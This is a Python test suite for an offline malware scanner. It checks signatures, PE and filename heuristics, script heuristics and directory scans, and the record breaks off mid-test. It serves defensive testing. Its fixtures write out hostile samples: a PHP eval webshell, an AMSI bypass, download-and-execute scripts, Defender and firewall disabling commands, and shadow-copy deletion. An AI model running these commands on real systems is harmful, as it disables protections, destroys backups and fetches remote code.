"""Tests for the built-in offline file scanner: signatures, heuristics, ZIP inspection and the Scanner page.

Run:
    .venv\\Scripts\\python.exe -m unittest discover -s tests -p "test_*.py" -v
"""
from __future__ import annotations

import hashlib
import io
import json
import os
import shutil
import struct
import subprocess
import sys
import tempfile
import threading
import time
import unittest
import zipfile
from pathlib import Path
from unittest import mock

ROOT = Path(__file__).resolve().parents[1]
if str(ROOT) not in sys.path:
    sys.path.insert(0, str(ROOT))

os.environ.setdefault("QT_QPA_PLATFORM", "offscreen")
_SESSION_DATA = tempfile.mkdtemp(prefix="totalityx_scanner_tests_")
os.environ["TOTALITYX_DATA_DIR"] = _SESSION_DATA

from PySide6.QtWidgets import QApplication  # noqa: E402

from totalityx.core import config, logger, paths, scanner, signatures  # noqa: E402
from totalityx.ui.pages import scanner_page as scanner_page_module  # noqa: E402
from totalityx.ui.pages.scanner_page import ScannerPage  # noqa: E402

_APP = QApplication.instance() or QApplication([])


def tearDownModule():
    # Close the rotating log file first: Windows cannot delete an open file.
    import logging

    root = logging.getLogger("totalityx")
    for handler in list(root.handlers):
        handler.close()
        root.removeHandler(handler)
    shutil.rmtree(_SESSION_DATA, ignore_errors=True)


# ---------------------------------------------------------------------------
# Fixtures
# ---------------------------------------------------------------------------

SCRIPT_DROPPER = b"powershell -w hidden -ep bypass -enc SQBFAFgA"
SCRIPT_ENCODED = b"powershell.exe -NoProfile -EncodedCommand SQBFAFgA"
MIMIKATZ_MARKER = b"sekurlsa::logonpasswords"
WANNACRY_MARKER = b"... @WanaDecryptor@ ..."


def _sha(data: bytes) -> str:
    return hashlib.sha256(data).hexdigest()


def _section(name: str, vsize: int = 0x1000, vaddr: int = 0x1000, raw_size: int = 0x200,
             raw_ptr: int = 0x400, chars: int = 0x60000020) -> dict:
    # 0x60000020 = CODE | EXECUTE | READ; 0xE0000020 adds WRITE.
    return {"name": name, "vsize": vsize, "vaddr": vaddr, "raw_size": raw_size, "raw_ptr": raw_ptr, "chars": chars}


def _make_pe(*sections, entry_point: int = 0x1000, pe64: bool = False) -> bytes:
    """Build a minimal valid PE header (enough for parse_pe)."""
    if not sections:
        sections = (_section(".text"),)
    opt_size = 240 if pe64 else 224
    buf = bytearray(0x40)
    buf[0:2] = b"MZ"
    struct.pack_into("<I", buf, 0x3C, 0x40)
    buf += b"PE\x00\x00" + struct.pack("<HHIIIHH", 0x14C, len(sections), 0, 0, 0, opt_size, 0x0102)
    opt = bytearray(opt_size)
    struct.pack_into("<H", opt, 0, 0x20B if pe64 else 0x10B)
    struct.pack_into("<I", opt, 16, entry_point)
    buf += opt
    for sec in sections:
        buf += sec["name"].encode("latin-1")[:8].ljust(8, b"\x00")
        buf += struct.pack("<IIII", sec["vsize"], sec["vaddr"], sec["raw_size"], sec["raw_ptr"])
        buf += b"\x00" * 12  # relocations, line numbers and their counts
        buf += struct.pack("<I", sec["chars"])
    return bytes(buf)


def _zip_bytes(entries: dict, compression: int = zipfile.ZIP_DEFLATED) -> bytes:
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w", compression) as zf:
        for name, data in entries.items():
            zf.writestr(name, data)
    return buf.getvalue()


def _mark_encrypted(data: bytes, entry_name: str) -> bytes:
    """Set the 'encrypted' flag bit on one entry (local + central headers)."""
    raw = bytearray(data)
    name = entry_name.encode("utf-8")
    pos = 0
    while True:
        idx = raw.find(b"PK\x03\x04", pos)
        if idx < 0:
            break
        fn_len = struct.unpack_from("<H", raw, idx + 26)[0]
        if bytes(raw[idx + 30: idx + 30 + fn_len]) == name:
            flags = struct.unpack_from("<H", raw, idx + 6)[0]
            struct.pack_into("<H", raw, idx + 6, flags | 0x1)
        pos = idx + 4
    pos = 0
    while True:
        idx = raw.find(b"PK\x01\x02", pos)
        if idx < 0:
            break
        fn_len = struct.unpack_from("<H", raw, idx + 28)[0]
        if bytes(raw[idx + 46: idx + 46 + fn_len]) == name:
            flags = struct.unpack_from("<H", raw, idx + 8)[0]
            struct.pack_into("<H", raw, idx + 8, flags | 0x1)
        pos = idx + 4
    return bytes(raw)


def _rules(data: bytes, name: str, **kwargs) -> set[str]:
    return {m["rule"] for m in scanner.analyze_bytes(data, name, **kwargs)}


def _threat(**overrides) -> dict:
    base = {
        "severity": "medium", "severity_ru": "Подозрение", "name": "Двойное расширение",
        "names": ["Двойное расширение"], "category": "Эвристика имени",
        "reason": "Имя файла содержит два расширения — .pdf и .exe.", "rules": ["heur:double_extension"],
        "path": r"C:\Temp\report.pdf.exe", "container": None, "entry": None,
        "location": r"C:\Temp\report.pdf.exe", "size": 1234, "sha256": "ab" * 32,
    }
    base.update(overrides)
    return base


class ScannerTestBase(unittest.TestCase):
    """Every test gets its own data directory (logs/journal/config) and scan root."""

    def setUp(self):
        self._old_env = os.environ.get("TOTALITYX_DATA_DIR")
        self.data_dir = tempfile.mkdtemp(prefix="totalityx_scanner_data_")
        self.scan_dir = Path(tempfile.mkdtemp(prefix="totalityx_scanner_root_", dir=os.environ.get("TEMP", None)))
        os.environ["TOTALITYX_DATA_DIR"] = self.data_dir
        self.addCleanup(self._cleanup)

    def _cleanup(self):
        if self._old_env is None:
            os.environ.pop("TOTALITYX_DATA_DIR", None)
        else:
            os.environ["TOTALITYX_DATA_DIR"] = self._old_env
        shutil.rmtree(self.scan_dir, ignore_errors=True)
        shutil.rmtree(self.data_dir, ignore_errors=True)

    def _write(self, rel: str, data) -> Path:
        path = self.scan_dir / rel
        path.parent.mkdir(parents=True, exist_ok=True)
        if isinstance(data, str):
            data = data.encode("utf-8")
        path.write_bytes(data)
        return path


# ---------------------------------------------------------------------------
# Built-in signature database (in memory: nothing touches the disk)
# ---------------------------------------------------------------------------

class SignatureTests(ScannerTestBase):
    def test_eicar_pattern_is_assembled_and_never_stored_verbatim(self):
        self.assertEqual(len(signatures.EICAR_TEST_STRING), 68)
        self.assertEqual(_sha(signatures.EICAR_TEST_STRING), signatures.EICAR_SHA256)
        self.assertEqual(
            signatures.EICAR_SHA256, "275a021bbfb6489e54d471899f7db9d1663fc695ec2fe2a2c4538aabf651fd0f"
        )
        src = Path(signatures.__file__).read_bytes()
        self.assertNotIn(signatures.EICAR_TEST_STRING, src)
        self.assertNotIn(b"X5O!P%@AP[4\\PZX54(P^)7CC)7}$EICAR-STANDARD", src)

    def test_db_summary_lists_all_rule_groups(self):
        text = signatures.db_summary()
        self.assertIn(signatures.DB_VERSION, text)
        self.assertIn(f"{len(signatures.HASH_SIGNATURES)} SHA-256", text)
        self.assertIn(f"{signatures.content_pattern_count()} шаблонов", text)
        self.assertIn(f"{len(signatures.NAME_RULES)} масок", text)

    def test_eicar_detected_by_content_and_hash_in_memory(self):
        matches = scanner.analyze_bytes(signatures.EICAR_TEST_STRING, "eicar.com")
        rules = {m["rule"] for m in matches}
        self.assertEqual(rules, {"eicar", "eicar_sha256"})
        self.assertTrue(all(m["severity"] == "high" for m in matches))

    def test_eicar_partial_or_other_name_does_not_hash_match(self):
        tail_only = b"EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*"
        self.assertEqual(scanner.analyze_bytes(tail_only, "eicar.com"), [])
        lowered = signatures.EICAR_TEST_STRING.lower()
        rules = _rules(lowered, "eicar.txt")
        self.assertEqual(rules, {"eicar"})  # content rule is case-insensitive, hash is not

    def test_eicar_like_content_inside_larger_file_is_detected_by_content(self):
        data = b"prefix " + signatures.EICAR_TEST_STRING + b" suffix"
        matches = scanner.analyze_bytes(data, "sample.bin")
        self.assertEqual({m["rule"] for m in matches}, {"eicar"})

    def test_content_signatures(self):
        cases = [
            (WANNACRY_MARKER, "wannacry_markers"),
            (b"switch iuqerfsodp9ifjaposdfjhgosurijfaewrwergwea.com", "wannacry_markers"),
            (b"sekurlsa::minidump x " + MIMIKATZ_MARKER, "mimikatz_markers"),
            (b"lsadump::sam /system:x", "mimikatz_markers"),
            (b"<?php eval(" + bytes([36]) + b"_POST['cmd']); ?>", "php_webshell"),
            (b"<?php assert(" + bytes([36]) + b"_REQUEST['x']); ?>", "php_webshell"),
            (b"cmd /c vssadmin delete shadows /all /quiet", "shadow_copy_delete"),
            (b"wmic shadowcopy delete", "shadow_copy_delete"),
        ]
        for data, expected in cases:
            with self.subTest(expected=expected, data=data[:32]):
                rules = _rules(data, "sample.bin")
                self.assertIn(expected, rules)

    def test_content_matching_is_case_insensitive(self):
        self.assertEqual(_rules(b"junk @wanadecryptor@ junk", "sample.bin"), {"wannacry_markers"})
        self.assertEqual(_rules(b"SEKURLSA::LOGONPASSWORDS", "sample.bin"), {"mimikatz_markers"})

    def test_clean_content_matches_nothing(self):
        rules = _rules(b"Hello, this is a perfectly normal text file about flowers and music.\n", "poem.txt")
        self.assertEqual(rules, set())

    def test_custom_hash_signature_is_applied_to_whole_file(self):
        data = b"completely harmless test payload 12345"
        digest = _sha(data)
        rule = {
            "id": "test_hash", "name": "Тестовая сигнатура", "severity": "high",
            "category": "Сигнатура", "description": "Тестовое описание.hash",
        }
        with mock.patch.dict(signatures.HASH_SIGNATURES, {digest: rule}):
            matches = scanner.analyze_bytes(data, "payload.bin")
            self.assertEqual([m["rule"] for m in matches], ["test_hash"])
            self.assertEqual(matches[0]["name"], "Тестовая сигнатура")
            self.assertEqual(scanner.analyze_bytes(b"other bytes", "payload.bin"), [])

    def test_signature_across_read_chunk_boundaries(self):
        data = b"A" * 13 + b"@WanaDecryptor@" + b"B" * 20 + signatures.EICAR_TEST_STRING + b"C" * 5
        with mock.patch.object(scanner, "READ_CHUNK", 16):
            rules = _rules(data, "chunked.bin")
        self.assertIn("wannacry_markers", rules)
        self.assertIn("eicar", rules)


# ---------------------------------------------------------------------------
# Filename, PE and script heuristics
# ---------------------------------------------------------------------------

class HeuristicTests(ScannerTestBase):
    def test_double_extension(self):
        for name in ("report.pdf.exe", "invoice.docx.scr", "photo.jpeg.exe", "archive.zip.cmd", "file.pdf.EXE"):
            with self.subTest(name=name):
                self.assertEqual(_rules(b"plain bytes", name), {"heur:double_extension"})
        for name in ("archive.tar.gz", "my.report.pdf", "setup.EXE", "readme.txt", "notes.docx"):
            with self.subTest(name=name):
                self.assertEqual(_rules(b"plain bytes", name), set())

    def test_double_extension_reason_mentions_both_extensions(self):
        matches = scanner.analyze_bytes(b"plain", "report.pdf.exe")
        self.assertEqual(len(matches), 1)
        self.assertEqual(matches[0]["severity"], "medium")
        self.assertEqual(matches[0]["category"], "Эвристика имени")
        self.assertIn(".pdf", matches[0]["reason"])
        self.assertIn(".exe", matches[0]["reason"])

    def test_name_rules(self):
        cases = {
            "tasksche.exe": "wannacry_names",
            "taskdl.exe": "wannacry_names",
            "mimikatz_x64.exe": "mimikatz_names",
            "mimikatz.dll": "mimikatz_names",
            "HOW_TO_DECRYPT_FILES.txt": "ransom_notes",
            "readme_decrypt_instructions.txt": "ransom_notes",
            "svch0st.exe": "masquerade_typos",
        }
        for name, expected in cases.items():
            with self.subTest(name=name):
                rules = _rules(b"plain bytes", name)
                self.assertIn(expected, rules)
                self.assertNotIn("heur:double_extension", rules)

    def test_bidi_override_in_filename(self):
        rules = _rules(b"plain", "photo\u202efdp.exe")
        self.assertEqual(rules, {"heur:bidi_name"})
        self.assertEqual(_rules(b"plain", "photo_fdp.exe"), set())

    def test_system_file_outside_windows_is_suspicious(self):
        win = "C:\\Windows"
        self.assertFalse(scanner._system_masquerade(win + r"\System32\svchost.exe", "svchost.exe", win))
        self.assertFalse(scanner._system_masquerade(win + r"\svchost.exe", "svchost.exe", win))
        self.assertTrue(scanner._system_masquerade("C:\\Users\\Public\\svchost.exe", "svchost.exe", win))
        self.assertFalse(scanner._system_masquerade(win + r"\System32\svchost.exe", "svchost.exe", ""))
        # In-memory buffer with no directory context is outside the Windows folder.
        rules = _rules(b"plain", "svchost.exe", windows_dir=win)
        self.assertEqual(rules, {"heur:system_masquerade"})
        # A path inside the configured Windows folder (even a custom one) is not flagged.
        inside = str(Path.cwd() / "svchost.exe")
        self.assertEqual(_rules(b"plain", inside, windows_dir=str(Path.cwd())), set())

    # --- PE ---------------------------------------------------------------
    def test_parse_pe_valid_and_invalid(self):
        pe = scanner.parse_pe(_make_pe())
        self.assertIsNotNone(pe)
        self.assertFalse(pe["is_64"])
        self.assertEqual([s["name"] for s in pe["sections"]], [".text"])
        self.assertEqual(pe["entry_point"], 0x1000)
        pe64 = scanner.parse_pe(_make_pe(pe64=True))
        self.assertTrue(pe64["is_64"])
        for bad in (b"", b"MZ", b"MZ" + b"\x00" * 100, b"hello world" * 20, _make_pe()[:0x50], b"MZ" + b"\x00" * 58 + b"PE\x00\x00"):
            with self.subTest(length=len(bad)):
                self.assertIsNone(scanner.parse_pe(bad))

    def test_clean_pe_triggers_no_heuristics(self):
        pe = _make_pe(_section(".text", vaddr=0x1000, vsize=0x1000, raw_size=0x200), entry_point=0x1000)
        self.assertEqual(_rules(pe, "program.exe"), set())

    def test_packer_sections_are_detected(self):
        cases = [
            (("UPX0", "UPX1"), "UPX", "heur:packer:upx"),
            (("MPRESS1",), "MPRESS", "heur:packer:mpress"),
            ((".aspack",), "ASPack", "heur:packer:aspack"),
            (("PEC2",), "PECompact", "heur:packer:pecompact"),
            ((".themida",), "Themida / WinLicense", "heur:packer:themida_winlicense"),
            ((".vmp0",), "VMProtect", "heur:packer:vmprotect"),
            ((".enigma1",), "Enigma Protector", "heur:packer:enigma_protector"),
            ((".nsp0",), "NsPack", "heur:packer:nspack"),
            ((".petite",), "Petite", "heur:packer:petite"),
            (("FSG!",), "FSG", "heur:packer:fsg"),
            (("MEW",), "MEW", "heur:packer:mew"),
        ]
        for markers, label, rule_id in cases:
            with self.subTest(label=label):
                sections = [_section(m, vaddr=0x1000 + i * 0x1000) for i, m in enumerate(markers)]
                if not any(m.upper() in ("UPX1", "MPRESS2") for m in markers):
                    sections.append(_section(".text", vaddr=0x5000))
                pe = _make_pe(*sections, entry_point=0x5000 if sections[-1]["name"] == ".text" else 0x1000)
                matches = scanner.analyze_bytes(pe, "packed.exe")
                by_id = {m["rule"]: m for m in matches}
                self.assertIn(rule_id, by_id)
                self.assertEqual(by_id[rule_id]["severity"], "medium")
                self.assertEqual(by_id[rule_id]["category"], "Эвристика PE")
                self.assertIn(label, by_id[rule_id]["name"])
                self.assertIn(label, by_id[rule_id]["reason"])

    def test_upx_entry_point_outside_sections_is_not_reported_when_inside(self):
        # Entry point 0x2000 lies inside the second (UPX1) section.
        pe = _make_pe(_section("UPX0", vaddr=0x1000, raw_size=0), _section("UPX1", vaddr=0x2000), entry_point=0x2000)
        rules = _rules(pe, "packed.exe")
        self.assertIn("heur:packer:upx", rules)
        self.assertNotIn("heur:pe_entry", rules)

    def test_rwx_section(self):
        pe = _make_pe(_section(".data", vaddr=0x1000, chars=0xE0000020), entry_point=0x1000)
        rules = _rules(pe, "program.exe")
        self.assertEqual(rules, {"heur:pe_rwx"})
        # Empty RWX section is ignored (no real code/data there).
        empty = _make_pe(_section(".bss", vsize=0, raw_size=0, chars=0xE0000020), entry_point=0)
        self.assertEqual(_rules(empty, "program.exe"), set())

    def test_entry_point_outside_sections(self):
        pe = _make_pe(_section(".text", vaddr=0x1000, vsize=0x1000, raw_size=0x200), entry_point=0x9000)
        matches = scanner.analyze_bytes(pe, "program.exe")
        self.assertEqual([m["rule"] for m in matches], ["heur:pe_entry"])
        self.assertIn("0x9000", matches[0]["reason"])

    def test_pe_disguised_under_non_executable_extension(self):
        pe = _make_pe()
        self.assertEqual(_rules(pe, "invoice.pdf"), {"heur:pe_disguised"})
        self.assertEqual(_rules(pe, "notes.dat"), {"heur:pe_disguised"})
        self.assertEqual(_rules(pe, "program.exe"), set())
        self.assertEqual(_rules(pe, "library.dll"), set())
        combo = _rules(_make_pe(_section(".data", chars=0xE0000020)), "photo.jpg")
        self.assertEqual(combo, {"heur:pe_rwx", "heur:pe_disguised"})

    # --- scripts ------------------------------------------------------------
    def test_encoded_powershell(self):
        self.assertEqual(_rules(SCRIPT_ENCODED, "task.ps1"), {"heur:script:encoded_powershell"})
        self.assertEqual(_rules(b"pwsh -enc SQBFAFgA", "task.ps1"), {"heur:script:encoded_powershell"})
        self.assertEqual(_rules(b"Write-Host 'powershell is installed'", "task.ps1"), set())

    def test_hidden_window_and_policy_bypass(self):
        data = b"powershell -w hidden -ExecutionPolicy Bypass -File C:\\x.ps1"
        self.assertEqual(_rules(data, "run.ps1"), {"heur:script:hidden_bypass"})
        data2 = b"powershell.exe -WindowStyle Hidden -ep Unrestricted -File x.ps1"
        self.assertEqual(_rules(data2, "run.ps1"), {"heur:script:hidden_bypass"})
        self.assertEqual(_rules(b"powershell -w hidden -File x.ps1", "run.ps1"), set())
        self.assertEqual(_rules(b"powershell -ExecutionPolicy Bypass -File x.ps1", "run.ps1"), set())

    def test_download_and_execute(self):
        ps = b"$u='http://example.invalid/p.ps1'; Invoke-WebRequest $u -OutFile p.ps1; Start-Process p.ps1"
        self.assertEqual(_rules(ps, "get.ps1"), {"heur:script:download_exec"})
        vbs = (b'Set x = CreateObject("MSXML2.XMLHTTP")\n'
               b'x.Open "GET", "http://example.invalid/a.exe"\n'
               b'CreateObject("WScript.Shell").Run "a.exe"')
        self.assertEqual(_rules(vbs, "get.vbs"), {"heur:script:download_exec"})
        self.assertEqual(_rules(b"Write-Host 'https://example.com'", "get.ps1"), set())
        self.assertEqual(_rules(b"Invoke-WebRequest http://example.invalid/a -OutFile a", "get.ps1"), set())

    def test_encoded_payload(self):
        payload = (b"$p = [Convert]::FromBase64String('" + b"A" * 120 + b"'); Invoke-Expression $p")
        self.assertEqual(_rules(payload, "stage.ps1"), {"heur:script:encoded_payload"})
        js = b"eval(atob('" + b"B" * 110 + b"'))"
        self.assertEqual(_rules(js, "stage.js"), {"heur:script:encoded_payload"})
        short = b"$p = [Convert]::FromBase64String('AAAA'); Invoke-Expression $p"
        self.assertEqual(_rules(short, "stage.ps1"), set())

    def test_amsi_bypass(self):
        data = (b"[Ref].Assembly.GetType('System.Management.Automation.AmsiUtils')"
                b".GetField('amsiInitFailed','NonPublic,Static').SetValue($null,$true)")
        self.assertEqual(_rules(data, "bypass.ps1"), {"heur:script:amsi_bypass"})
        self.assertEqual(_rules(b"Write-Host 'hello from amsi test'", "clean.ps1"), set())

    def test_defense_disable_commands(self):
        cases = [
            b"Set-MpPreference -DisableRealtimeMonitoring $true",
            b"Set-MpPreference -DisableBehaviorMonitoring 1 -DisableIOAVProtection 1",
            b"netsh advfirewall set allprofiles state off",
            b"sc stop WinDefend",
            b"sc.exe delete wscsvc",
            b'reg add "HKLM\\SOFTWARE\\Policies\\Microsoft\\Windows Defender" /v DisableAntiSpyware /t REG_DWORD /d 1 /f',
        ]
        for data in cases:
            with self.subTest(data=data[:40]):
                self.assertIn("heur:script:defense_disable", _rules(data, "off.ps1"))
        self.assertEqual(_rules(b"Set-MpPreference -ExclusionPath C:\\Temp", "ok.ps1"), set())

    def test_shadow_copy_deletion_in_scripts_and_plain_files(self):
        text = b"vssadmin delete shadows /all /quiet"
        bat_rules = _rules(text, "wipe.bat")
        self.assertIn("shadow_copy_delete", bat_rules)
        self.assertIn("heur:script:shadow_delete", bat_rules)
        self.assertEqual(_rules(text, "notes.bin"), {"shadow_copy_delete"})
        for data in (b"wmic shadowcopy delete", b"wbadmin delete catalog -quiet",
                     b"bcdedit /set {default} recoveryenabled no"):
            with self.subTest(data=data[:30]):
                self.assertIn("heur:script:shadow_delete", _rules(data, "wipe.cmd"))

    def test_script_encodings(self):
        text = "powershell -w hidden -ep bypass -enc SQBFAFgA"
        utf16 = b"\xff\xfe" + text.encode("utf-16-le")
        rules = _rules(utf16, "hidden.ps1")
        self.assertIn("heur:script:encoded_powershell", rules)
        self.assertIn("heur:script:hidden_bypass", rules)
        utf16_no_bom = text.encode("utf-16-le")
        self.assertIn("heur:script:hidden_bypass", _rules(utf16_no_bom, "hidden.ps1"))
        cp1251 = "# Проверка\r\npowershell -w hidden -ep bypass -enc AAAA".encode("cp1251")
        self.assertIn("heur:script:hidden_bypass", _rules(cp1251, "hidden.ps1"))

    def test_script_heuristics_are_not_applied_to_non_script_extensions(self):
        self.assertEqual(_rules(SCRIPT_DROPPER, "log.txt"), set())
        self.assertEqual(_rules(SCRIPT_DROPPER, "data.bin"), set())

    def test_clean_scripts_and_documents_pass(self):
        for name, data in (
            ("clean.ps1", b"Write-Host 'Hello'; Get-ChildItem C:\\Temp | Select-Object Name"),
            ("clean.vbs", b'WScript.Echo "Hello"'),
            ("clean.bat", b"@echo off\r\necho Hello\r\npause"),
            ("clean.js", b"console.log('hello');"),
        ):
            with self.subTest(name=name):
                self.assertEqual(_rules(data, name), set())


# ---------------------------------------------------------------------------
# Directory scanning (quick vs full, limits, cancellation, journal)
# ---------------------------------------------------------------------------

class FileScanTests(ScannerTestBase):
    def _populate(self):
        root = self.scan_dir
        self._write("report.pdf.exe", b"MZ" + b"\x00" * 16)
        self._write("dropper.ps1", SCRIPT_DROPPER)
        self._write("svchost.exe", b"benign bytes")
        self._write("creds.txt", MIMIKATZ_MARKER)
        self._write("readme.md", b"hello")
        self._write("sub/clean.exe", b"just text")
        return root

    def test_quick_scan_filters_extensions_and_reports(self):
        root = self._populate()
        events: list[dict] = []
        live: list[dict] = []
        res = scanner.scan("quick", zip_enabled=False, roots=[str(root)],
                           progress=events.append, on_threat=live.append)
        self.assertEqual(res["mode"], "quick")
        self.assertEqual(res["roots"], [os.path.abspath(str(root))])
        self.assertFalse(res["zip_enabled"])
        self.assertFalse(res["cancelled"])
        self.assertEqual(res["files_seen"], 6)
        self.assertEqual(res["files_scanned"], 4)       # 3 exe + 1 ps1
        self.assertEqual(res["files_skipped_filter"], 2)  # creds.txt + readme.md
        self.assertEqual(res["files_skipped_size"], 0)
        self.assertEqual(res["dirs_scanned"], 2)
        self.assertEqual(res["errors"], 0)
        self.assertEqual(res["threats_total"], 3)
        self.assertEqual(res["threats_high"], 0)
        self.assertEqual(res["threats_medium"], 3)
        self.assertEqual(res["archives_scanned"], 0)
        expected_bytes = sum((root / rel).stat().st_size for rel in
                             ("report.pdf.exe", "dropper.ps1", "svchost.exe", "sub/clean.exe"))
        self.assertEqual(res["bytes_scanned"], expected_bytes)

        by_loc = {t["location"]: t for t in res["threats"]}
        self.assertEqual(set(by_loc), {
            str(root / "report.pdf.exe"), str(root / "dropper.ps1"), str(root / "svchost.exe"),
        })
        report = by_loc[str(root / "report.pdf.exe")]
        self.assertEqual(report["name"], "Двойное расширение")
        self.assertEqual(report["rules"], ["heur:double_extension"])
        self.assertEqual(report["severity_ru"], "Подозрение")
        self.assertEqual(report["sha256"], _sha(b"MZ" + b"\x00" * 16))
        self.assertEqual(report["size"], 18)
        self.assertEqual(report["path"], report["location"])
        self.assertIsNone(report["container"])
        self.assertIsNone(report["entry"])
        self.assertIn("два расширения", report["reason"])

        dropper = by_loc[str(root / "dropper.ps1")]
        self.assertEqual(dropper["name"], "Запуск закодированной команды PowerShell")
        self.assertEqual(set(dropper["rules"]), {"heur:script:encoded_powershell", "heur:script:hidden_bypass"})
        self.assertEqual(len(dropper["names"]), 2)

        masq = by_loc[str(root / "svchost.exe")]
        self.assertEqual(masq["rules"], ["heur:system_masquerade"])
        self.assertIn("вне папки Windows", masq["reason"])

        # creds.txt was skipped by the quick filter.
        self.assertNotIn(str(root / "creds.txt"), by_loc)

        # Live callback saw the same findings.
        self.assertEqual(len(live), 3)
        self.assertEqual({t["location"] for t in live}, set(by_loc))

        # Progress: starts with "start", ends with "done", final snapshot is complete.
        self.assertEqual(events[0]["phase"], "start")
        self.assertEqual(events[-1]["phase"], "done")
        self.assertTrue(all(e["phase"] in ("start", "scan", "done") for e in events))
        final = events[-1]
        self.assertEqual(final["files_scanned"], 4)
        self.assertEqual(final["threats_medium"], 3)
        self.assertEqual(final["mode"], "quick")
        self.assertEqual(final["current"], "")
        self.assertGreaterEqual(final["elapsed"], 0.0)

        # Action journal entry.
        entries = logger.read_actions(limit=5)
        self.assertTrue(entries)
        entry = entries[0]
        self.assertEqual(entry["action"], "Сканирование файлов")
        self.assertTrue(entry["ok"])
        self.assertIn("режим: быстрое", entry["details"])
        self.assertIn("проверено файлов: 4 (в ZIP-архивах: 0)", entry["details"])
        self.assertIn("архивов: 0", entry["details"])
        self.assertIn("угроз: 0, подозрений: 3", entry["details"])
        self.assertIn(f"Двойное расширение — {root / 'report.pdf.exe'}", entry["details"])
        self.assertIn(f"Запуск закодированной команды PowerShell — {root / 'dropper.ps1'}", entry["details"])

    def test_full_scan_checks_every_file(self):
        root = self._populate()
        res = scanner.scan("full", zip_enabled=False, roots=[str(root)])
        self.assertEqual(res["mode"], "full")
        self.assertEqual(res["files_seen"], 6)
        self.assertEqual(res["files_scanned"], 6)
        self.assertEqual(res["files_skipped_filter"], 0)
        self.assertEqual(res["threats_total"], 4)
        self.assertEqual(res["threats_high"], 1)
        self.assertEqual(res["threats_medium"], 3)
        self.assertEqual(res["threats"][0]["severity"], "high")
        self.assertEqual(res["threats"][0]["name"], "Mimikatz (кража учётных данных)")
        self.assertEqual(res["threats"][0]["location"], str(root / "creds.txt"))
        self.assertEqual(res["threats"][0]["severity_ru"], "Угроза")
        self.assertEqual(res["threats"][0]["rules"], ["mimikatz_markers"])
        # Severity ordering: all high findings come before medium ones.
        ranks = [scanner.SEVERITY_RANK[t["severity"]] for t in res["threats"]]
        self.assertEqual(ranks, sorted(ranks))
        entries = logger.read_actions(limit=1)
        self.assertIn("режим: полное", entries[0]["details"])
        self.assertIn("угроз: 1, подозрений: 3", entries[0]["details"])

    def test_clean_tree_reports_nothing(self):
        root = self.scan_dir
        self._write("readme.md", b"hello")
        self._write("sub/photo.jpg", b"\xff\xd8\xff\xe0" + b"jpeg data")
        self._write("data.bin", b"\x00\x01\x02\x03" * 10)
        quick = scanner.scan("quick", zip_enabled=False, roots=[str(root)])
        self.assertEqual(quick["files_scanned"], 0)
        self.assertEqual(quick["files_skipped_filter"], 3)
        self.assertEqual(quick["threats_total"], 0)
        self.assertEqual(quick["threats"], [])
        full = scanner.scan("full", zip_enabled=False, roots=[str(root)])
        self.assertEqual(full["files_scanned"], 3)
        self.assertEqual(full["files_skipped_filter"], 0)
        self.assertEqual(full["threats_total"], 0)
        entry = logger.read_actions(limit=1)[0]
        self.assertIn("угроз: 0, подозрений: 0", entry["details"])
        self.assertNotIn("найдено:", entry["details"])

    def test_oversized_files_skip_content_but_keep_name_checks(self):
        root = self.scan_dir
        self._write("big.pdf.exe", b"@WanaDecryptor@" + b"x" * 200)
        self._write("small.exe", b"tiny")
        with mock.patch.object(scanner, "MAX_FILE_SCAN_BYTES", 10):
            res = scanner.scan("quick", zip_enabled=False, roots=[str(root)])
        self.assertEqual(res["files_seen"], 2)
        self.assertEqual(res["files_scanned"], 1)
        self.assertEqual(res["files_skipped_size"], 1)
        self.assertEqual(res["threats_total"], 1)
        threat = res["threats"][0]
        self.assertEqual(threat["location"], str(root / "big.pdf.exe"))
        self.assertEqual(threat["rules"], ["heur:double_extension"])  # content marker was not read
        self.assertEqual(threat["sha256"], "")
        self.assertEqual(threat["size"], 215)

    def test_cancel_during_scan_returns_partial_results(self):
        root = self.scan_dir
        for name in ("a.ps1", "b.ps1", "c.ps1"):
            self._write(name, SCRIPT_ENCODED)
        cancel = threading.Event()
        events: list[dict] = []

        def on_threat(_threat_dict):
            cancel.set()

        res = scanner.scan("quick", zip_enabled=False, roots=[str(root)], cancel=cancel,
                           on_threat=on_threat, progress=events.append)
        self.assertTrue(res["cancelled"])
        self.assertEqual(res["threats_total"], 1)
        self.assertEqual(res["files_scanned"], 1)
        self.assertEqual(events[-1]["phase"], "cancelled")
        entry = logger.read_actions(limit=1)[0]
        self.assertIn("остановлено пользователем", entry["details"])

    def test_pre_cancelled_event_skips_everything(self):
        root = self.scan_dir
        self._write("a.exe", b"data")
        cancel = threading.Event()
        cancel.set()
        events: list[dict] = []
        res = scanner.scan("quick", zip_enabled=True, roots=[str(root)], cancel=cancel, progress=events.append)
        self.assertTrue(res["cancelled"])
        self.assertEqual(res["files_scanned"], 0)
        self.assertEqual(res["threats_total"], 0)
        self.assertEqual([e["phase"] for e in events], ["start", "cancelled"])

    def test_broken_callbacks_do_not_abort_scan(self):
        root = self.scan_dir
        self._write("evil.ps1", SCRIPT_ENCODED)

        def boom(*_args, **_kwargs):
            raise RuntimeError("callback failure")

        res = scanner.scan("quick", zip_enabled=False, roots=[str(root)], progress=boom, on_threat=boom)
        self.assertFalse(res["cancelled"])
        self.assertEqual(res["threats_total"], 1)

    def test_scan_roots_and_mode_validation(self):
        self.assertEqual(scanner.scan_roots("quick"), [scanner.system_drive_root()])
        with mock.patch.dict(os.environ, {"SystemDrive": "D:"}, clear=False):
            self.assertEqual(scanner.scan_roots("quick"), ["D:\\"])
        with mock.patch.dict(os.environ, {"SystemRoot": r"E:\Windows"}, clear=True):
            self.assertEqual(scanner.scan_roots("quick"), ["E:\\"])
        with mock.patch.dict(os.environ, {}, clear=True):
            self.assertEqual(scanner.scan_roots("quick"), ["C:\\"])
        full_roots = scanner.scan_roots("full")
        self.assertTrue(full_roots)
        self.assertTrue(all(len(r) == 3 and r[1:] == ":\\" for r in full_roots))
        self.assertEqual(full_roots, scanner._fixed_drive_roots() or [scanner.system_drive_root()])
        with self.assertRaises(ValueError):
            scanner.scan_roots("turbo")
        with self.assertRaises(ValueError):
            scanner.scan("turbo", roots=[str(self.scan_dir)])
        with self.assertRaises(ValueError):
            scanner.scan_zip_bytes(b"", mode="turbo")

    def test_junction_is_not_followed(self):
        root = self.scan_dir
        self._write("target/tool.ps1", SCRIPT_ENCODED)
        link = root / "loop"
        created = subprocess.run(
            ["cmd", "/c", "mklink", "/J", str(link), str(root)], capture_output=True, text=True,
        )
